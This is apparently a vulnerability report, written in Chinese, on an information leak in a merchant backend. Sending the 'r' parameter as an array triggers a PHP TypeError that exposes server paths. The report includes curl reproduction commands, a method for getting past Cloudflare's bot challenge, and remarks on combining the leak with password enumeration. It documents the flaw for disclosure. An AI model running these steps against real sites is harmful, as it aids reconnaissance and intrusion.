# mch 商户后台（Tuki 框架）display_errors 开启 → 数组型 r 参数泄露绝对路径与框架结构

## 结论
Tuki 自研框架的前端控制器 `public/index.php` 直接对路由参数 `$_GET['r']` 做字符串操作（`trim()`），
没有类型校验。把 `r` 以数组形式传入即产生未捕获的 `TypeError`；该部署生产环境 **display_errors 处于开启**，
异常完整渲染到响应中，回显：

- 应用绝对路径 `/var/www/seagm-merchant/library/Tuki.php`
- 框架文件名与行号 `Tuki.php:153`
- 入口文件与行号 `public/index.php(31)`
- `include(...)` 包含链

由此可确认：该主机为调试态开启部署（同产品另一部署同位置仅 500/0B 无栈），并拿到部署根路径与框架结构，
可与该部署「登录无限频」叠加，为后续定向验证（模板/日志/配置路径探测、口令枚举）提供路径情报。
本条本身**未直接取得源码或凭据**，属低危信息泄露。

## 前置条件
1. 目标位于 Cloudflare Managed Challenge 后：先用真浏览器（xvfb + Playwright，headless=False）过一次盾，
   取得 `cf_clearance`。该 Cookie 绑定**出口 IP + UA**。
2. 后续所有 curl 必须 `--noproxy '*'` 直连，并沿用获证时同一个 `User-Agent`；
   否则拿到 403 / `Just a moment`（约 5589B，CF 挑战页）而非应用响应。
3. 串行发送，间隔 ≥3s。

## 请求

### 0) 基线：确认路径由 PHP 正常执行
```http
GET /index.php HTTP/2
Host: mch.example.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) ... Chrome/159.0.0.0 Safari/537.36
Cookie: cf_clearance=<valid>
```
期望：`HTTP/2 200`，约 3319B，`<title>B2B Dashboard`（登录页）。
若这里返回的是源码文本而非页面，说明是「静态源码下发」类问题（另一条漏洞），不是本条。

### 1) 触发未捕获 TypeError
```http
GET /?r[]=index HTTP/2
Host: mch.example.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64) ... Chrome/159.0.0.0 Safari/537.36
Cookie: cf_clearance=<valid>
```
期望响应：`HTTP/2 200`，约 391B，正文即错误页：
```html
<br />
<b>Fatal error</b>: Uncaught TypeError: trim(): Argument #1 ($string) must be of type string,
array given in /var/www/<app>/library/Tuki.php:153
Stack trace:
#0 /var/www/<app>/library/Tuki.php(153): trim()
#1 /var/www/<app>/public/index.php(31): include('...')
#2 {main}
  thrown in <b>/var/www/<app>/library/Tuki.php</b> on line <b>153</b><br />
```

### 2) 复现性确认（排除缓存/偶发）
```http
GET /?r[0][1]=x HTTP/2   （同 UA / Cookie）
```
期望：同为 200 / 391B，且正文与第 1 步逐字节相同（sha256 一致）。

## 判据
- 200 + 极小体积（数百字节）+ 纯 PHP `Fatal error` 正文（无 HTML 模板）⇒ display_errors 开启且异常未被捕获。
- 正文含 `/var/www/...` 或 `.../library/Tuki.php`、`.../public/index.php(...)` ⇒ 绝对路径与框架结构泄露。
- 用「正常 GET /index.php 为 200/3319B 登录页」做阴性对照，证明路径确实由 PHP 执行。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 / 5589B `Just a moment` | 未带 cf_clearance、出口 IP 变了或 UA 不一致 |
| 拿到代理/边缘页 | 走了系统或平台代理，未用 `--noproxy '*'` |
| 500 / 0B 无栈 | 该部署关闭了 display_errors 或全局异常 handler 接管（同产品另一部署即此状态） |
| 无异常但页面正常 | 框架版本对 `r` 做了 `(string)` 强转，改试 `r[0][1]`、`r[key]` 等嵌套/关联写法 |

## 复现命令
```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ... Chrome/159.0.0.0 Safari/537.36'
CF='<cf_clearance value>'
H='https://mch.example.com'

curl -sS --noproxy '*' -H "User-Agent: $UA" -b "cf_clearance=$CF" \
     -o /dev/null -w 'baseline %{http_code} %{size_download}\n' "$H/index.php"

curl -sS --noproxy '*' -H "User-Agent: $UA" -b "cf_clearance=$CF" \
     "$H/?r[]=index" -w '\n%{http_code} %{size_download}\n'

curl -sS --noproxy '*' -H "User-Agent: $UA" -b "cf_clearance=$CF" \
     "$H/?r[0][1]=x" -o r_nested.body -w '%{http_code} %{size_download}\n'
sha256sum r_nested.body
```